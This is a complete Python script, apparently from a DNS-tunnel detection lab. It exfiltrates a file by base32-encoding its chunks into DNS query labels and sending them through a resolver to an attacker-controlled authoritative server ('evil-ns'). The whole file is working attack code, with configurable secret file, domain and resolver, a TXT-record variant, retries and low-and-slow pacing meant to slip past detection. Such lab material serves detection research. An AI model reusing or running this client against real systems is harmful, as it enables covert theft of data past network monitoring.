#!/usr/bin/env python3
"""
tunnel_client.py - DNS tunnel exfiltration client for the dns-tunnel lab (step 6).

This is the attacker's client, running on the victim container. It reads the
synthetic secret file (~/secret.txt), splits it into chunks, encodes every chunk
with base32, and carries the data out in the labels of ordinary DNS queries:

    <seq>.<total>.<session>.<checksum>.<data>.t.<assigned-domain>

The query is sent to the lab resolver (192.168.50.2) on UDP port 53, exactly as
a normal stub resolver would. The resolver forwards the "t.<assigned-domain>" part of
the namespace to the attacker's authoritative server on evil-ns (10.0.0.10,
port 5353). The victim never talks to evil-ns directly, so the resolver is both
the carrier and the defender's observation point.

Wire format (one label group per query, left to right):

    seq       4+ decimal digits; 0000 is the manifest, 0001.. are data chunks
    total     number of data chunks in this transfer
    session   8 lower-case hex characters, one random value per run
    checksum  first 8 hex characters of SHA-256(chunk)        (per-chunk check)
    data      base32(chunk), lower case, '=' padding removed

The manifest (seq = 0000) carries base32(SHA-256(whole file)) in its data field,
so the server can verify the reassembled file end to end. A query therefore
looks like this, with the encoded payload in the leftmost labels:

    0003.0016.4f2a9c11.8d3e0b77.mfrggzdfmztwq2lk.t.sync-cdn-123456.test

Because every query carries fresh data, one client produces many different,
long, high-entropy subdomains under one parent domain in a short time. That is
the signal the windowed detector scores on the resolver.

The client sends A records by default. --qtype TXT switches the carrier to TXT
queries, which is the alternative attack condition used by the evaluation.

Only the Python standard library and dnslib are used.

Usage:
    tunnel_client.py                           one transfer, then exit
    tunnel_client.py --qtype TXT               TXT carrier
    tunnel_client.py --chunk-size 30           larger chunks (still one label)
    tunnel_client.py --interval 1.0            low-and-slow pacing
    tunnel_client.py --domain sync-cdn-123456.test override the case-domain.txt file
    tunnel_client.py --resolver 192.168.50.2   override /etc/resolv.conf
    tunnel_client.py --secret-file other.txt   other file to exfiltrate
    tunnel_client.py --dry-run                 print the queries, send nothing
"""

import argparse
import base64
import hashlib
import os
import socket
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

try:
    from dnslib import DNSRecord
except ImportError:          # --dry-run still works without dnslib
    DNSRecord = None

HERE = Path(__file__).resolve().parent
DEFAULT_RESOLVER = "192.168.50.2"
RESOLVER_PORT = 53
TIMEOUT = 2.0
RCODE_NAMES = {
    0: "NOERROR",
    1: "FORMERR",
    2: "SERVFAIL",
    3: "NXDOMAIN",
    4: "NOTIMP",
    5: "REFUSED",
}


# ---------- encoding helpers ----------

def b32e(data):
    """Encode bytes as lower-case base32 without '=' padding (DNS friendly)."""
    return base64.b32encode(data).decode("ascii").rstrip("=").lower()


def checksum8(data):
    """Per-chunk check value carried in the query name (8 hex characters)."""
    return hashlib.sha256(data).hexdigest()[:8]


# ---------- local configuration ----------

def utc():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def read_text(path, what):
    try:
        return Path(path).read_text(encoding="utf-8").strip()
    except OSError as error:
        sys.exit("cannot read %s (%s): %s" % (what, path, error))


def resolver_from_resolv_conf():
    """First real nameserver in /etc/resolv.conf.

    Docker writes its embedded resolver (127.0.0.11) into every container at
    start. The lab's lab-resolv.service replaces it with 192.168.50.2, but if
    that unit has not run yet, Docker's address cannot answer lab names. Skip it
    and use the lab resolver instead.
    """
    try:
        with open("/etc/resolv.conf") as f:
            for line in f:
                parts = line.split()
                if len(parts) >= 2 and parts[0] == "nameserver":
                    if parts[1] != "127.0.0.11":
                        return parts[1]
    except OSError:
        pass
    return DEFAULT_RESOLVER


def local_ip(resolver):
    """The victim's address on the interface that reaches the resolver."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.connect((resolver, RESOLVER_PORT))
        return sock.getsockname()[0]
    except OSError:
        return "0.0.0.0"
    finally:
        sock.close()


# ---------- DNS transport ----------

def ask(sock, resolver, qname, qtype, timeout):
    """Send one question and return (rcode, rtt_ms).

    rcode is None on timeout. The deadline covers the whole wait, not just one
    recvfrom, so a slow or blocked path cannot hang the client.
    """
    question = DNSRecord.question(qname, qtype)
    started = time.monotonic()
    sock.sendto(question.pack(), (resolver, RESOLVER_PORT))
    deadline = started + timeout
    while True:
        left = deadline - time.monotonic()
        if left <= 0:
            return None, (time.monotonic() - started) * 1000
        sock.settimeout(left)
        try:
            data, _ = sock.recvfrom(4096)
        except socket.timeout:
            return None, (time.monotonic() - started) * 1000
        try:
            reply = DNSRecord.parse(data)
        except Exception:               # malformed packet: ignore it
            continue
        if reply.header.id == question.header.id:
            return reply.header.rcode, (time.monotonic() - started) * 1000


def send_once(log, sock, resolver, qname, qtype, seq, retries, timeout):
    """Send one query with retries; return (status, rcode_name, rtt_ms).

    status is "ok", "blocked" or "failed". NXDOMAIN is what the resolver returns
    once its RPZ rule blocks the assigned domain, so it ends the transfer at once.
    """
    for attempt in range(retries + 1):
        rcode, rtt = ask(sock, resolver, qname, qtype, timeout)
        name = "TIMEOUT" if rcode is None else RCODE_NAMES.get(rcode, str(rcode))
        if rcode == 0:
            log("%s SENT seq=%s qname=%s %s rcode=%s rtt=%.1fms attempt=%d"
                % (utc(), seq, qname, qtype, name, rtt, attempt + 1))
            return "ok", name, rtt
        if rcode == 3:
            log("%s BLOCKED seq=%s qname=%s rcode=%s rtt=%.1fms"
                % (utc(), seq, qname, name, rtt))
            return "blocked", name, rtt
        log("%s RETRY seq=%s qname=%s %s rcode=%s rtt=%.1fms attempt=%d"
            % (utc(), seq, qname, qtype, name, rtt, attempt + 1))
        time.sleep(0.5 * (attempt + 1))
    return "failed", name, rtt


# ---------- the transfer ----------

def build_queries(data, suffix, session, chunk_size):
    """Return [(seq, total, qname)] for one file, manifest first.

    Each query's label list is built by _query(); the data field may be split
    over several labels when a large --chunk-size makes the base32 text longer
    than the 63-character DNS label limit.
    """
    chunks = [data[i:i + chunk_size] for i in range(0, len(data), chunk_size)]
    total = len(chunks)
    digest = hashlib.sha256(data).digest()

    queries = [(0, total, _query(0, total, session, checksum8(digest),
                                 b32e(digest), suffix))]
    for index, chunk in enumerate(chunks, start=1):
        checksum = checksum8(chunk)
        queries.append((index, total,
                        _query(index, total, session, checksum, b32e(chunk), suffix)))
    return queries, total, digest.hex()


def _query(seq, total, session, checksum, payload, suffix):
    """Build one qname, splitting a long base32 payload into 63-char labels."""
    labels = ["%04d" % seq, "%04d" % total, session, checksum]
    labels.extend(payload[i:i + 63] for i in range(0, len(payload), 63))
    qname = ".".join(labels + [suffix])
    if len(qname) > 253:
        sys.exit("query name too long (%d bytes); lower --chunk-size" % len(qname))
    if any(len(label) > 63 for label in labels):
        sys.exit("DNS label too long; lower --chunk-size")
    return qname


def main():
    ap = argparse.ArgumentParser(description="DNS tunnel exfiltration client")
    ap.add_argument("--secret-file", default=str(HERE / "secret.txt"),
                    help="file to exfiltrate (default: ~/secret.txt)")
    ap.add_argument("--domain-file", default=str(HERE / "case-domain.txt"),
                    help="file holding the assigned domain")
    ap.add_argument("--domain", default=None,
                    help="assigned domain; overrides --domain-file")
    ap.add_argument("--resolver", default=None,
                    help="resolver IP; default: first nameserver in /etc/resolv.conf")
    ap.add_argument("--qtype", choices=("A", "TXT"), default="A",
                    help="record type carrying the uplink (default: A)")
    ap.add_argument("--chunk-size", type=int, default=20,
                    help="plain bytes per query before base32 (default: 20)")
    ap.add_argument("--interval", type=float, default=0.25,
                    help="seconds between queries (default: 0.25; use >5 for low-and-slow)")
    ap.add_argument("--session", default=None,
                    help="8 hex characters; default: random per run")
    ap.add_argument("--retries", type=int, default=2,
                    help="retries per query after SERVFAIL or timeout (default: 2)")
    ap.add_argument("--timeout", type=float, default=TIMEOUT,
                    help="seconds to wait for one DNS answer (default: 2)")
    ap.add_argument("--log", default=str(HERE / "tunnel-client.log"),
                    help="client log (default: ~/tunnel-client.log)")
    ap.add_argument("--dry-run", action="store_true",
                    help="print the queries that would be sent; send nothing")
    a = ap.parse_args()

    if a.chunk_size < 1:
        ap.error("--chunk-size must be at least 1")
    if a.interval < 0:
        ap.error("--interval cannot be negative")
    if a.retries < 0:
        ap.error("--retries cannot be negative")

    try:
        secret = Path(a.secret_file).read_bytes()
    except OSError as error:
        sys.exit("cannot read secret file (%s): %s" % (a.secret_file, error))
    if not secret:
        sys.exit("secret file is empty: %s" % a.secret_file)
    case_domain = (a.domain or read_text(a.domain_file, "assigned domain")).strip(".").lower()
    if not case_domain:
        sys.exit("assigned domain is empty")
    suffix = case_domain if case_domain.startswith("t.") else "t." + case_domain

    session = (a.session or os.urandom(4).hex()).lower()
    if len(session) != 8 or any(c not in "0123456789abcdef" for c in session):
        sys.exit("--session must be exactly 8 hex characters")

    queries, total, file_sha256 = build_queries(secret, suffix, session,
                                                a.chunk_size)
    resolver = a.resolver or resolver_from_resolv_conf()

    if a.dry_run:
        print("# secret=%s bytes=%d chunks=%d session=%s suffix=%s resolver=%s qtype=%s"
              % (a.secret_file, len(secret), total, session, suffix, resolver, a.qtype))
        for seq, _, qname in queries:
            print("%s %s seq=%d" % (qname, a.qtype, seq))
        print("# sha256=%s" % file_sha256)
        return 0

    if DNSRecord is None:
        sys.exit("dnslib is missing (pip3 install dnslib)")

    log_file = open(a.log, "a", buffering=1)    # line buffered: always current

    def log(line):
        log_file.write(line + "\n")

    log("# start %s host=%s resolver=%s suffix=%s qtype=%s session=%s bytes=%d chunks=%d sha256=%s"
        % (utc(), local_ip(resolver), resolver, suffix, a.qtype, session,
           len(secret), total, file_sha256))
    print("dns-tunnel client: %d bytes -> %d %s queries under %s via %s"
          % (len(secret), total, a.qtype, suffix, resolver))
    print("session %s, file sha256 %s" % (session, file_sha256))

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(a.timeout)
    try:
        for position, (seq, _, qname) in enumerate(queries):
            status, name, _ = send_once(log, sock, resolver, qname, a.qtype,
                                        seq, a.retries, a.timeout)
            if status == "blocked":
                message = ("NXDOMAIN at seq %d: the resolver is blocking %s "
                           "(stop detector or clear RPZ to retry)" % (seq, case_domain))
                log("%s ABORT %s" % (utc(), message))
                print("aborted: " + message)
                return 2
            if status == "failed":
                message = "no usable answer for seq %d (%s)" % (seq, name)
                log("%s ABORT %s" % (utc(), message))
                print("aborted: " + message)
                return 3
            if position < len(queries) - 1 and a.interval:
                time.sleep(a.interval)
    except KeyboardInterrupt:
        log("%s ABORT interrupted" % utc())
        print("interrupted")
        return 130
    finally:
        sock.close()

    log("%s DONE session=%s chunks=%d sha256=%s" % (utc(), session, total, file_sha256))
    print("done: %d chunks sent; no block observed" % total)
    print("server side: check the exfil log on evil-ns (session %s)" % session)
    return 0


if __name__ == "__main__":
    sys.exit(main())
